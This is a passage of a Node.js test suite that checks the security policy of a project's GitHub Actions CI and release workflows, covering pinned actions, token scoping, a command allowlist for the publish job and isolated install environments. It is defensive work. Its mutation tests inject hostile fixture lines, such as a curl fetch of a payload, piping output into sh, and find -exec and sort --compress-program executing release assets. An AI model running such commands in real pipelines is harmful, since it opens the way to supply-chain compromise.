import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import path from "node:path";
import test from "node:test";
import { ASSET_NAMES, SKILL_NAMES } from "./distribution-contract.mjs";

const root = path.resolve(import.meta.dirname, "../..");
const pinnedAction =
  /uses:\s+[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+@[a-f0-9]{40}(?:\s+#.*)?$/u;
const PUBLISH_COMMAND_ALLOWLIST = new Set([
  ".",
  "basename",
  "cat",
  "cd",
  "cmp",
  "echo",
  "exit",
  "find",
  "gh",
  "printf",
  "read",
  "set",
  "sha256sum",
  "sort",
  "test",
]);

function jobSource(source, name) {
  const jobs = source.indexOf("\njobs:\n");
  assert.notEqual(jobs, -1, "workflow must define jobs");
  const body = source.slice(jobs + 7);
  const start = body.search(new RegExp(`^  ${name}:\\n`, "m"));
  assert.notEqual(start, -1, `missing job ${name}`);
  const rest = body.slice(start);
  const next = rest.slice(1).search(/^  [a-z][a-z0-9-]*:\n/m);
  return next === -1 ? rest : rest.slice(0, next + 1);
}

function assertPinnedActions(source) {
  const uses = source.match(/^\s*- uses:\s+.+$/gmu) ?? [];
  assert.ok(uses.length > 0, "workflow must use actions");
  for (const line of uses) assert.match(line.trim(), pinnedAction);
}

function assertCheckoutDoesNotPersistCredentials(source) {
  const checkouts = source.match(/actions\/checkout@[a-f0-9]{40}/gu) ?? [];
  const disabled =
    source.match(
      /actions\/checkout@[a-f0-9]{40}[^\n]*\n\s+with:\n\s+persist-credentials: false/gu,
    ) ?? [];
  assert.ok(checkouts.length > 0, "workflow must checkout source");
  assert.equal(disabled.length, checkouts.length);
}

function assertVerifiedMetadataConsumption(job) {
  assert.equal(
    job.match(/^\s*\. release-metadata\/release\.env$/gmu)?.length,
    1,
    "each release job must source verifier-produced metadata exactly once",
  );
  assert.equal(
    job.match(/^\s*cat release-metadata\/release\.env >> "\$GITHUB_ENV"$/gmu)
      ?.length,
    1,
    "each release job must export the validated metadata without reparsing it",
  );
  assert.doesNotMatch(job, /jq\s+-e?r[^\n]*\.distribution/u);
}

function isolatedClientEnvironment(home) {
  return String.raw`HOME="${home}"\s+XDG_CONFIG_HOME="${home}/\.config"\s+XDG_DATA_HOME="${home}/\.local/share"\s+XDG_CACHE_HOME="${home}/\.cache"\s+XDG_STATE_HOME="${home}/\.local/state"\s+CODEX_HOME="${home}/\.codex"`;
}

const isolatedInstallSmokeEnvironment = isolatedClientEnvironment(
  String.raw`\$work/home`,
);

function assertEveryClientExecutionIsIsolated(
  source,
  environment,
  execution,
  label,
) {
  const normalized = source.replace(/\\\r?\n/gu, " ");
  const executions = normalized.match(new RegExp(execution, "gu")) ?? [];
  assert.ok(executions.length > 0, `${label} must execute the client`);
  const isolatedExecutions =
    normalized.match(
      new RegExp(
        `${environment}(?:\\s+(?:PATH|NODE_EXTRA_CA_CERTS|CURL_CA_BUNDLE)="[^"]*")*\\s+${execution}`,
        "gu",
      ),
    ) ?? [];
  assert.equal(
    isolatedExecutions.length,
    executions.length,
    `${label} must isolate every installer and page execution`,
  );
}

function assertInstallSmokeEnvironmentIsolation(job) {
  const normalized = job.replace(/\\\r?\n/gu, " ");
  assertEveryClientExecutionIsIsolated(
    job,
    isolatedInstallSmokeEnvironment,
    String.raw`(?:sh "\$PWD/release-assets/\$OPENPAGE_INSTALLER_ASSET"|"\$page")\s+(?:--|config\s+)`,
    "install smoke",
  );
  for (const command of [
    String.raw`"\$page" --version`,
    String.raw`"\$page" --help`,
    String.raw`"\$page" config get api-url --json`,
  ]) {
    assert.match(
      normalized,
      new RegExp(`${isolatedInstallSmokeEnvironment}\\s+${command}`, "u"),
      `install smoke command must use the isolated client environment: ${command}`,
    );
  }
  assert.match(
    normalized,
    new RegExp(
      `${isolatedInstallSmokeEnvironment}\\s+sh "\\$PWD/release-assets/\\$OPENPAGE_INSTALLER_ASSET" --uninstall`,
      "u",
    ),
    "candidate uninstall must use the same isolated client environment",
  );
  const pageCommands = normalized.match(/"\$page"\s+(?:--|config\s+)/gu) ?? [];
  const isolatedPageCommands =
    normalized.match(
      new RegExp(
        `${isolatedInstallSmokeEnvironment}\\s+"\\$page"\\s+(?:--|config\\s+)`,
        "gu",
      ),
    ) ?? [];
  assert.equal(
    isolatedPageCommands.length,
    pageCommands.length,
    "every post-install page command must use the isolated client environment",
  );
}

function assertProjectPnpmActivation(job) {
  assert.equal(
    job.match(/run: sh scripts\/activate-pnpm\.sh/gu)?.length,
    1,
    "each pnpm job must activate the packageManager version exactly once",
  );
  assert.doesNotMatch(
    job,
    /(?:corepack\s+prepare|pnpm\/action-setup[^\n]*\n(?:.|\n){0,160}?version:)[^\n]*pnpm@?\d/iu,
  );
  const checkout = job.indexOf("actions/checkout@");
  const activation = job.indexOf("run: sh scripts/activate-pnpm.sh");
  const install = job.indexOf("pnpm install --frozen-lockfile");
  assert.ok(
    checkout >= 0 && activation > checkout && install > activation,
    "project pnpm must be activated after checkout and before dependency installation",
  );
}

function assertNodeVersionMatrix(job, label) {
  assert.match(
    job,
    /strategy:\n\s+fail-fast: false\n\s+matrix:\n(?:\s+[a-z-]+:.*\n)*\s+node-version: \[24, 26\]/u,
    `${label} must explicitly test Node 24 and Node 26`,
  );
  assert.match(
    job,
    /node-version: \$\{\{ matrix\.node-version \}\}/u,
    `${label} must use the Node version matrix for setup-node`,
  );
}

function workflowRunBlocks(job) {
  const lines = job.split("\n");
  const blocks = [];
  for (let index = 0; index < lines.length; index += 1) {
    const scalar = /^(\s*)(?:-\s+)?run:\s+([^|>].*)$/u.exec(lines[index]);
    if (scalar !== null) {
      blocks.push(scalar[2]);
      continue;
    }
    const match = /^(\s*)(?:-\s+)?run:\s*([|>])[-+]?\s*$/u.exec(lines[index]);
    if (match === null) continue;
    const indentation = match[1].length;
    const body = [];
    for (index += 1; index < lines.length; index += 1) {
      const line = lines[index];
      if (line.trim() !== "" && line.search(/\S/u) <= indentation) {
        index -= 1;
        break;
      }
      body.push(line.slice(Math.min(line.length, indentation + 2)));
    }
    blocks.push(body.join(match[2] === ">" ? " " : "\n"));
  }
  return blocks;
}

function commandsInShellBlock(block) {
  const normalized = block.replace(/\\\r?\n/gu, " ");
  let quote;
  let escaped = false;
  const masked = [...normalized]
    .map((character) => {
      if (escaped) {
        escaped = false;
        return quote === undefined ? character : " ";
      }
      if (quote === '"' && character === "\\") {
        escaped = true;
        return " ";
      }
      if (character === "'" || character === '"') {
        if (quote === undefined) {
          quote = character;
          return character;
        }
        if (quote === character) {
          quote = undefined;
          return character;
        }
      }
      return quote === undefined || character === "\n" ? character : " ";
    })
    .join("");
  const dynamicExecutable =
    /(?:^|\n|[;|()]|&&|\bthen\b|\bdo\b)\s*(?:(?:if|while|until|!)\s+)?(?:(?:[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|[^\s;|&()]+)?)\s+)*(?:["'`]|\$[{(A-Za-z_])/gmu;
  assert.doesNotMatch(
    masked,
    dynamicExecutable,
    "publish commands must use a statically auditable executable",
  );
  const commands = [];
  const commandPosition =
    /(?:^|\n|[;|()]|&&|\bthen\b|\bdo\b)\s*(?:(?:if|while|until|!)\s+)?(?:(?:[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|[^\s;|&()]+)?)\s+)*([^\s;|&()]+)/gmu;
  for (const match of masked.matchAll(commandPosition)) {
    const commandOffset = match.index + match[0].lastIndexOf(match[1]);
    if (masked[commandOffset + match[1].length] === "=") continue;
    if (/^[A-Za-z_][A-Za-z0-9_]*=\$$/u.test(match[1])) continue;
    if (!["done", "else", "fi", "then", "do"].includes(match[1]))
      commands.push(match[1]);
  }
  return commands;
}

function assertPublishRunIsolation(job) {
  const blocks = workflowRunBlocks(job);
  assert.ok(blocks.length > 0, "publish must contain auditable run blocks");
  for (const block of blocks) {
    assert.doesNotMatch(
      block,
      /`/u,
      "publish run blocks must not use backtick command substitution",
    );
    assert.doesNotMatch(
      block,
      /(?<![>&])&(?![>&])/u,
      "publish run blocks must not launch background commands",
    );
    assert.doesNotMatch(
      block.replace(/\\\r?\n/gu, " "),
      /(?:^|[\s;|&(`])(?:bash|bun|node|npm|npx|pnpm|python[0-9.]*|sh)\b/u,
      "publish run blocks must not invoke script or runtime interpreters",
    );
    assert.doesNotMatch(
      block,
      /(?:^|[\s'"/])(?:apps|packages|scripts|skills)\//u,
      "publish run blocks must not execute or inspect repository code",
    );
    assertPublishBuiltinArguments(block);
    for (const command of commandsInShellBlock(block)) {
      const normalizedPath = command.replaceAll("\\", "/");
      assert.doesNotMatch(
        normalizedPath,
        /(?:^|\/)release-assets(?:\/|$)/u,
        `publish must not execute a release asset: ${command}`,
      );
      const executable = path.posix.basename(normalizedPath);
      assert.ok(
        executable !== "" && executable !== "..",
        `publish executable cannot be normalized: ${command}`,
      );
      assert.equal(
        command,
        executable,
        `publish commands must not execute an explicit path: ${command}`,
      );
      assert.ok(
        PUBLISH_COMMAND_ALLOWLIST.has(executable),
        `publish command is outside the allowlist: ${command}`,
      );
    }
  }
}

function assertPublishBuiltinArguments(block) {
  const normalized = block.replace(/\\\r?\n/gu, " ");
  const commandBoundary = String.raw`(?:^|\n|[;|()]|&&|\bthen\b|\bdo\b)\s*`;

  for (const match of normalized.matchAll(
    new RegExp(`${commandBoundary}\\.\\s+([^;\\n|&()]+)`, "gmu"),
  )) {
    assert.equal(
      match[1].trim(),
      "release-metadata/release.env",
      "publish may source only verifier-produced release metadata",
    );
  }

  for (const match of normalized.matchAll(
    new RegExp(`${commandBoundary}find\\s+([^;\\n|&)]+)`, "gmu"),
  )) {
    assert.equal(
      match[1].trim(),
      "release-assets -maxdepth 1 -type f -print",
      "publish find is limited to listing regular release assets",
    );
  }

  for (const match of normalized.matchAll(
    new RegExp(
      `${commandBoundary}gh\\s+([^\\s;|&()]+)(?:\\s+([^\\s;|&()]+))?`,
      "gmu",
    ),
  )) {
    const [, group, action] = match;
    assert.ok(
      group === "api" ||
        (group === "release" && ["upload", "view"].includes(action)),
      `publish gh command is outside the fixed API/release surface: ${group}${action === undefined ? "" : ` ${action}`}`,
    );
  }

  assert.doesNotMatch(
    normalized,
    /\bsort\b[^\n;|&()]*(?:--compress-program(?:=|\s)|--files0-from(?:=|\s))/u,
    "publish sort must not invoke a helper program or consume an alternate file list",
  );
}

function assertPublishGhApiPolicy(job) {
  const normalized = job.replace(/\\\r?\n/gu, " ");
  const calls = [];
  let searchFrom = 0;
  while (searchFrom < normalized.length) {
    const match = /\bgh\s+api\b/gu.exec(normalized.slice(searchFrom));
    if (match === null) break;
    const offset = searchFrom + match.index;
    const lineEnd = normalized.indexOf("\n", offset);
    const nextCall = normalized.indexOf("gh api", offset + match[0].length);
    const end = Math.min(
      lineEnd === -1 ? normalized.length : lineEnd,
      nextCall === -1 ? normalized.length : nextCall,
    );
    const command = normalized.slice(offset, end);
    const routes = [...command.matchAll(/["'](repos\/[^"']+)["']/gu)];
    assert.equal(
      routes.length,
      1,
      `publish gh api must contain exactly one quoted repository route: ${command.trim()}`,
    );
    const methodFlags = [
      ...command.matchAll(
        /(?:^|\s)(?:--method(?:=|\s+)|-X(?:=|\s+)?)([A-Za-z]+)/gu,
      ),
    ];
    assert.ok(
      methodFlags.length <= 1,
      `publish gh api must contain at most one method: ${command.trim()}`,
    );
    const hasFields =
      /(?:^|\s)(?:(?:-f|-F)(?:=|\s|[A-Za-z_])|(?:--field|--raw-field)(?:=|\s))/u.test(
        command,
      );
    const method =
      methodFlags[0]?.[1].toUpperCase() ?? (hasFields ? "POST" : "GET");
    calls.push({ method, route: routes[0][1], offset });
    searchFrom = offset + match[0].length;
  }

  const expected = [
    ["DELETE", "repos/$REPOSITORY/releases/$RELEASE_ID"],
    ["GET", "repos/$REPOSITORY/releases/$RELEASE_ID"],
    ["GET", "repos/$REPOSITORY/releases/$RELEASE_ID"],
    ["GET", "repos/$REPOSITORY/releases/$RELEASE_ID/assets"],
    ["GET", "repos/$REPOSITORY/releases/$RELEASE_ID/assets"],
    ["PATCH", "repos/$REPOSITORY/releases/$RELEASE_ID"],
    ["POST", "repos/$REPOSITORY/releases"],
  ];
  assert.deepEqual(
    calls
      .map(({ method, route }) => [method, route])
      .sort(([leftMethod, leftRoute], [rightMethod, rightRoute]) =>
        `${leftMethod} ${leftRoute}`.localeCompare(
          `${rightMethod} ${rightRoute}`,
        ),
      ),
    expected,
    "publish gh api calls must stay on the current repository and current draft release ID",
  );

  const cleanup = job.indexOf(
    "- name: Remove only this run's unpublished draft",
  );
  assert.notEqual(cleanup, -1, "publish must define run-scoped draft cleanup");
  const deleteCalls = calls.filter(({ method }) => method === "DELETE");
  assert.equal(deleteCalls.length, 1);
  assert.ok(
    deleteCalls[0].offset > cleanup,
    "DELETE is allowed only inside the always-run draft cleanup step",
  );
  const cleanupBody = normalized.slice(cleanup);
  const draftLookup = cleanupBody.indexOf(
    'draft=$(gh api "repos/$REPOSITORY/releases/$RELEASE_ID" --jq .draft)',
  );
  const draftGuard = cleanupBody.indexOf('test "$draft" = true');
  const tagGuard = cleanupBody.indexOf('test "$tag" = "$RELEASE_TAG"');
  const deletion = cleanupBody.indexOf(
    'gh api --method DELETE "repos/$REPOSITORY/releases/$RELEASE_ID"',
  );
  assert.ok(
    draftLookup >= 0 &&
      draftLookup < draftGuard &&
      draftGuard < tagGuard &&
      tagGuard < deletion,
    "cleanup must verify the current run's draft ID and tag before deletion",
  );
}

function assertPublishGhEnvironmentPolicy(job) {
  const tokenBindings =
    job.match(/^\s+GH_TOKEN: \$\{\{ github\.token \}\}$/gmu) ?? [];
  assert.equal(
    tokenBindings.length,
    3,
    "each gh-using publish step must bind only the workflow token",
  );
  assert.equal(
    job.match(/\bGH_TOKEN\b/gu)?.length ?? 0,
    tokenBindings.length,
    "publish must not override or reference GH_TOKEN outside fixed step env bindings",
  );
  assert.doesNotMatch(
    job,
    /\b(?:GH_HOST|GH_ENTERPRISE_TOKEN)\b/u,
    "publish must not override the GitHub CLI host or enterprise token",
  );

  for (const block of workflowRunBlocks(job)) {
    const normalized = block.replace(/\\\r?\n/gu, " ");
    assert.doesNotMatch(
      normalized,
      /(?:^|[\s;|&()])(?:GH_HOST|GH_ENTERPRISE_TOKEN|GH_TOKEN)=/u,
      "publish commands must not override GitHub CLI environment variables",
    );
    assert.doesNotMatch(
      normalized,
      /\bgh\b[^\n;|&]*(?:--hostname(?:=|\s)|(?:^|\s)-H(?:=|\s))/u,
      "publish gh commands must not override the GitHub host",
    );
  }
}

function injectIntoFirstPublishRun(source, command) {
  const publishOffset = source.indexOf("\n  publish:\n");
  assert.notEqual(publishOffset, -1);
  const marker = "          set -eu\n";
  const markerOffset = source.indexOf(marker, publishOffset);
  assert.notEqual(markerOffset, -1);
  const insertAt = markerOffset + marker.length;
  return `${source.slice(0, insertAt)}${command}${source.slice(insertAt)}`;
}

function replaceInPublish(source, target, replacement) {
  const publishOffset = source.indexOf("\n  publish:\n");
  assert.notEqual(publishOffset, -1);
  const publish = source.slice(publishOffset);
  const mutation = publish.replace(target, replacement);
  assert.notEqual(mutation, publish, `missing publish fixture: ${target}`);
  return `${source.slice(0, publishOffset)}${mutation}`;
}

function removeEnvironmentBindingBeforeExecution(source, marker, variable) {
  const execution = source.indexOf(marker);
  assert.notEqual(execution, -1, `missing execution fixture: ${marker}`);
  const searchStart = Math.max(0, execution - 1_000);
  const beforeExecution = source.slice(searchStart, execution);
  let environment = -1;
  for (const match of beforeExecution.matchAll(/(?:^|[^A-Z_])HOME="/gmu))
    environment = searchStart + match.index + match[0].length - 'HOME="'.length;
  assert.ok(
    environment >= searchStart,
    `missing client environment before: ${marker}`,
  );
  const prefix = source.slice(environment, execution);
  const binding = new RegExp(`${variable}="[^"]*"\\s*`, "u");
  const mutation = prefix.replace(binding, "");
  assert.notEqual(
    mutation,
    prefix,
    `missing ${variable} fixture before: ${marker}`,
  );
  return `${source.slice(0, environment)}${mutation}${source.slice(execution)}`;
}

export function assertCiPolicy(source) {
  assert.match(
    source,
    /^on:\n  pull_request:\n  push:\n    branches: \[main\]$/m,
  );
  assert.match(source, /^permissions:\n  contents: read$/m);
  assert.doesNotMatch(source, /contents:\s+write/);
  assert.doesNotMatch(source, /pnpm@\d/u);
  const packageJob = jobSource(source, "package");
  const qualityJob = jobSource(source, "quality");
  assertNodeVersionMatrix(qualityJob, "CI quality job");
  assertProjectPnpmActivation(qualityJob);
  assertProjectPnpmActivation(packageJob);
  const install = packageJob.indexOf("pnpm install --frozen-lockfile");
  const build = packageJob.indexOf("run: pnpm build");
  const releasePackage = packageJob.indexOf(
    "pnpm release:package --output release-assets",
  );
  assert.ok(
    install >= 0 && build > install && releasePackage > build,
    "the clean package job must build the workspace before packaging",
  );
  assert.match(
    packageJob,
    /release:verify --assets release-assets > release-metadata\/distribution\.json/,
  );
  assert.match(packageJob, /\.distribution\.assetNames\[\]/);
  assert.doesNotMatch(
    packageJob,
    /assetNames[^\n]*length|length[^\n]*assetNames/u,
    "CI must not duplicate the verifier's fixed asset count",
  );
  assert.match(packageJob, /done < release-metadata\/release-assets\.txt/);
  for (const asset of ASSET_NAMES)
    assert.doesNotMatch(
      packageJob,
      new RegExp(asset.replaceAll(".", "\\.")),
      `CI must consume verifier metadata instead of spelling ${asset}`,
    );
  assert.match(source, /pnpm run ci/);
  assert.match(source, /pnpm release:package/);
  assert.match(source, /pnpm release:verify/);
  assert.match(
    packageJob,
    /pnpm release:candidate:smoke --assets release-assets/u,
  );
  assertCheckoutDoesNotPersistCredentials(source);
  assertPinnedActions(source);
}

export function assertReleasePolicy(source) {
  assert.match(source, /^on:\n  push:\n    tags:\n      - "v\*"$/m);
  assert.match(source, /^permissions:\n  contents: read$/m);
  assert.doesNotMatch(source, /pnpm@\d/u);
  assert.equal(
    source.match(/pnpm release:verify/g)?.length,
    1,
    "release workflow must invoke the verifier once to emit distribution metadata",
  );
  assert.match(
    source,
    /pnpm release:verify --assets release-assets --version "\$\{RELEASE_TAG#v\}" \\\n\s+--workflow-metadata release-metadata > release-metadata\/distribution\.json/u,
  );
  const publish = jobSource(source, "publish");
  const nonPublish = source.replace(publish, "");
  assert.doesNotMatch(nonPublish, /contents:\s+write/);
  assert.match(publish, /permissions:\n      contents: write/);
  assert.match(
    publish,
    /needs: \[verify-and-package, install-smoke, upgrade-smoke\]/,
  );
  assert.doesNotMatch(publish, /actions\/checkout/);
  assertPublishRunIsolation(publish);
  assertPublishGhApiPolicy(publish);
  assertPublishGhEnvironmentPolicy(publish);
  assert.doesNotMatch(publish, /OPENPAGE_INSTALLER_ASSET[^\n]*\s--/);
  assert.match(publish, /release already exists|already exists; refusing/);
  assert.match(publish, /-F draft=true/);
  assert.match(publish, /-F draft=false/);
  const checksum = publish.indexOf('sha256sum -c "$OPENPAGE_CHECKSUMS_ASSET"');
  const createDraft = publish.indexOf("-F draft=true");
  assert.ok(checksum >= 0 && checksum < createDraft);
  assert.match(
    publish,
    /if: \$\{\{ always\(\) && steps\.create\.outputs\.release_id != '' && steps\.publish\.outputs\.published != 'true' \}\}/,
  );
  assert.match(
    publish,
    /RELEASE_ID: \$\{\{ steps\.create\.outputs\.release_id \}\}/,
  );
  assert.match(publish, /releases\/\$RELEASE_ID" --jq \.draft/);
  assert.match(publish, /releases\/\$RELEASE_ID" --jq \.tag_name/);
  assert.match(
    publish,
    /--method DELETE "repos\/\$REPOSITORY\/releases\/\$RELEASE_ID"/,
  );
  assert.match(source, /matrix:\n        os: \[ubuntu-latest, macos-14\]/);
  const installSmoke = jobSource(source, "install-smoke");
  const verifyAndPackage = jobSource(source, "verify-and-package");
  const previousSelection = jobSource(source, "select-previous-release");
  const upgrade = jobSource(source, "upgrade-smoke");
  assertNodeVersionMatrix(verifyAndPackage, "release verification job");
  assertNodeVersionMatrix(installSmoke, "release install smoke job");
  assertNodeVersionMatrix(upgrade, "release upgrade smoke job");
  assert.equal(
    verifyAndPackage.match(/if: matrix\.node-version == 24/gu)?.length,
    5,
    "only the Node 24 release leg may produce or upload release assets",
  );
  assert.doesNotMatch(
    verifyAndPackage,
    /if: matrix\.node-version == 26/u,
    "the Node 26 release leg must not produce or upload release assets",
  );
  assert.match(
    previousSelection,
    /needs: verify-and-package[\s\S]*node-version: 24[\s\S]*name: previous-release-selection/u,
    "previous release selection must be produced once outside the matrix",
  );
  assert.doesNotMatch(
    previousSelection,
    /strategy:|matrix:/u,
    "previous release selection must not run as a matrix job",
  );
  assert.doesNotMatch(
    upgrade,
    /name: previous-release-selection/u,
    "matrix upgrade legs must not upload the shared selection artifact",
  );
  assertInstallSmokeEnvironmentIsolation(installSmoke);
  assertEveryClientExecutionIsIsolated(
    upgrade,
    isolatedClientEnvironment(String.raw`\$RUNNER_TEMP/upgrade-home`),
    String.raw`(?:sh "(?:\$RUNNER_TEMP/previous-assets|\$PWD/release-assets)/\$OPENPAGE_INSTALLER_ASSET"|"\$RUNNER_TEMP/upgrade-prefix/bin/page")\s+--`,
    "upgrade smoke",
  );
  assertProjectPnpmActivation(verifyAndPackage);
  assertProjectPnpmActivation(upgrade);
  for (const job of [verifyAndPackage, installSmoke, upgrade, publish])
    assertVerifiedMetadataConsumption(job);
  assert.equal(
    source.match(/jq\s+-e?r[^\n]*\.distribution/gu)?.length ?? 0,
    0,
    "release jobs must not independently parse distribution metadata",
  );
  assert.match(
    installSmoke,
    /\$OPENPAGE_INSTALLER_ASSET" --uninstall[\s\\]*\n\s+--prefix .* --skills all --non-interactive/,
  );
  assert.match(installSmoke, /test ! -e "\$page" && test ! -L "\$page"/);
  for (const target of [".codex", ".claude"]) {
    for (const skill of SKILL_NAMES) {
      assert.match(
        installSmoke,
        new RegExp(
          `test ! -e "\\$work/home/${target.replace(".", "\\.")}/skills/${skill}"`,
        ),
      );
    }
  }
  assert.match(installSmoke, /config_before=.*shasum -a 256 "\$config"/);
  assert.match(installSmoke, /shasum -a 256 "\$config"[^\n]+"\$config_before"/);
  assert.match(installSmoke, /foreign_before=.*shasum -a 256 .*foreign-client/);
  assert.match(
    installSmoke,
    /shasum -a 256 "\$work\/prefix with spaces\/bin\/foreign-client"[^\n]+"\$foreign_before"/,
  );
  assert.match(source, /github-origin-harness\.mjs/);
  assert.match(upgrade, /workflow-bootstrap-upgrade-smoke\.sh/);
  assert.match(
    upgrade,
    /workflow-bootstrap-upgrade-smoke\.sh[\s\\]*\n\s+"\$PWD\/release-assets" "\$RELEASE_TAG"[^\n]*[\s\\]*\n\s+[^\n]*"\$OPENPAGE_INSTALLER_ASSET"/,
  );
  assert.match(upgrade, /actions\/download-artifact@[a-f0-9]{40}/);
  assert.match(
    upgrade,
    /--assets "\$PWD\/release-assets" --tag "\$RELEASE_TAG"/,
  );
  assert.equal(
    (
      upgrade.match(
        /sh "\$PWD\/release-assets\/\$OPENPAGE_INSTALLER_ASSET" --version "\$RELEASE_TAG"/gu,
      ) ?? []
    ).length,
    2,
  );
  assert.match(upgrade, /upgrade-prefix\/bin\/page" --version.*RELEASE_TAG#v/);
  assert.match(upgrade, /needs\.select-previous-release\.outputs\.tag/u);
  assert.match(previousSelection, /node scripts\/release\/select-previous-release\.mjs/u);
  assert.match(
    previousSelection,
    /--artifact "\$RUNNER_TEMP\/previous-release-selection\.json"/u,
  );
  assert.match(previousSelection, /--github-output "\$GITHUB_OUTPUT"/u);
  assert.match(previousSelection, /name: previous-release-selection/u);
  const previousInstall = upgrade.indexOf("Install the previous release");
  const node24Setup = upgrade.indexOf("Use Node 24 for previous release installation");
  const matrixSetup = upgrade.indexOf("Restore matrix Node runtime for candidate");
  assert.ok(
    node24Setup >= 0 && node24Setup < previousInstall &&
      previousInstall < matrixSetup,
    "upgrade smoke must install the previous release on Node 24 before restoring the matrix runtime",
  );
  assert.match(upgrade, /node-version: 24/u);
  assert.match(upgrade, /node-version: \$\{\{ matrix\.node-version \}\}/u);
  assert.doesNotMatch(upgrade, /node -e ['"]const fs=/u);
  assert.match(upgrade, /corrupt-assets\/\$OPENPAGE_CLI_ASSET/);
  assert.match(publish, /done < "\$OPENPAGE_ASSET_NAMES_FILE"/);
  assert.doesNotMatch(publish, /A-Za-z0-9\._-/u);
  assert.match(publish, /gh release upload[^\n]+"\$@"/);
  assert.equal(
    (publish.match(/set -- "\$@" "release-assets\/\$asset"/gu) ?? []).length,
    1,
  );
  assert.doesNotMatch(
    publish,
    /set -- "\$@" "release-assets\/(?!\$asset")[^"\n]+"/u,
  );
  for (const asset of ASSET_NAMES) {
    assert.doesNotMatch(
      source,
      new RegExp(asset.replaceAll(".", "\\.")),
      `release jobs must consume verifier metadata instead of spelling ${asset}`,
    );
  }
  assertCheckoutDoesNotPersistCredentials(source);
  assertPinnedActions(source);
}

export function assertBootstrapUpgradeScript(source) {
  const before = source.indexOf("materialize-bootstrap.mjs --prefix");
  const harness = source.indexOf("github-origin-harness.mjs");
  const candidate = source.indexOf(
    'sh "$assets/$installer_asset" --version "$tag"',
  );
  const after = source.indexOf('"$prefix/bin/page" --version)" = "${tag#v}"');
  assert.ok(before >= 0 && before < harness);
  assert.ok(harness < candidate && candidate < after);
  assert.match(source, /--assets "\$assets" --tag "\$tag"/);
  assert.match(source, /installer_asset=\$6/);
  assert.match(
    source,
    /node scripts\/release\/validate-workflow-upgrade-inputs\.mjs[\s\\]*\n\s+--tag "\$tag" --installer-asset "\$installer_asset"/u,
  );
  assert.doesNotMatch(source, /A-Za-z0-9\._-|v\[0-9\]/u);
  assert.match(source, /grep -Fx 0\.0\.0/);
  assert.match(source, /versions\/0\.0\.0\/manifest\.json/);
  assert.doesNotMatch(
    source,
    /OPENPAGE_(?:API|DOWNLOAD)_ORIGIN|origin override/i,
  );
  assertEveryClientExecutionIsIsolated(
    source,
    isolatedClientEnvironment(String.raw`\$client_home`),
    String.raw`(?:sh "\$assets/\$installer_asset"|"\$prefix/bin/page")\s+--`,
    "bootstrap upgrade smoke",
  );
}

function assertCandidateCliSmoke(source) {
  assert.match(source, /verifyArchive\(\{/u);
  assert.match(source, /product: "cli"/u);
  assert.match(source, /await rename\(/u);
  assert.match(source, /execFileAsync\(page, \["--version"\]/u);
  assert.match(source, /execFileAsync\(page, \["--help"\]/u);
  assert.match(source, /timeout: 10_000/u);
  assert.match(source, /maxBuffer: 1024 \* 1024/u);
}

test("CI runs only read-only pull request and main gates", async () => {
  assertCiPolicy(
    await readFile(path.join(root, ".github/workflows/ci.yml"), "utf8"),
  );
});

test("release publishing is tag-only and cannot bypass verification jobs", async () => {
  assertReleasePolicy(
    await readFile(path.join(root, ".github/workflows/release.yml"), "utf8"),
  );
});

test("bootstrap workflow test upgrades its materialized state through the fixed-origin harness", async () => {
  assertBootstrapUpgradeScript(
    await readFile(
      path.join(root, "scripts/release/workflow-bootstrap-upgrade-smoke.sh"),
      "utf8",
    ),
  );
});

test("candidate CLI smoke executes the verified relocated asset with bounded subprocesses", async () => {
  const source = await readFile(
    path.join(root, "scripts/release/candidate-cli-smoke.mjs"),
    "utf8",
  );
  assertCandidateCliSmoke(source);
  assert.throws(() =>
    assertCandidateCliSmoke(source.replace("timeout: 10_000", "timeout: 0")),
  );
  assert.throws(() =>
    assertCandidateCliSmoke(source.replace('["--help"]', '["--version"]')),
  );
});

test("policy rejects write access outside publish", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const mutation = source.replace(
    "  verify-and-package:\n",
    "  verify-and-package:\n    permissions:\n      contents: write\n",
  );
  assert.throws(() => assertReleasePolicy(mutation));
});

test("policy rejects multiline interpreters and repository code in publish run blocks", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  for (const dangerous of [
    "          sh \\\n            scripts/release/publish-helper.sh\n",
    "          bash <<'SCRIPT'\n          printf 'unreviewed'\n          SCRIPT\n",
    "          printf '%s\\n' payload | \\\n            sh\n",
    "          node \\\n            packages/contracts/dist/main.js\n",
    '          test "$(bash /tmp/unreviewed)" = safe\n',
    "      - run: node scripts/release/publish-helper.mjs\n",
  ]) {
    const mutation = injectIntoFirstPublishRun(source, dangerous);
    assert.notEqual(mutation, source);
    assert.throws(() => assertReleasePolicy(mutation));
  }
});

test("policy rejects an unapproved publish executable even without repository paths", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  const mutation = injectIntoFirstPublishRun(
    source,
    "          curl https://example.invalid/payload\n",
  );
  assert.throws(() => assertReleasePolicy(mutation));
});

test("publish command parsing fails closed for paths and asset execution", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  for (const dangerous of [
    "          /bin/sh -c 'printf unsafe'\n",
    "          ./tool --publish\n",
    "          release-assets/tool\n",
    "          release-assets/gh release upload unexpected\n",
    '          "$RUNNER_TEMP/tool" --publish\n',
  ]) {
    assert.throws(() =>
      assertReleasePolicy(injectIntoFirstPublishRun(source, dangerous)),
    );
  }
});

test("publish builtins cannot source assets or delegate execution through find", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  for (const dangerous of [
    "          . release-assets/install-page.sh\n",
    "          . release-metadata/release.env unexpected-argument\n",
    "          find release-assets -type f -exec release-assets/tool {} \\;\n",
    "          find release-assets -type f -execdir ./tool {} \\;\n",
    "          gh extension exec unreviewed\n",
    "          sort --compress-program=release-assets/tool assets.txt\n",
  ]) {
    assert.throws(() =>
      assertReleasePolicy(injectIntoFirstPublishRun(source, dangerous)),
    );
  }
});

test("publish gh api stays on the current repository draft and deletes only in cleanup", async () => {
  const source = await readFile(
    path.join(root, ".github/workflows/release.yml"),
    "utf8",
  );
  for (const mutation of [
    source.replace(
      'gh api --method DELETE "repos/$REPOSITORY/releases/$RELEASE_ID"',
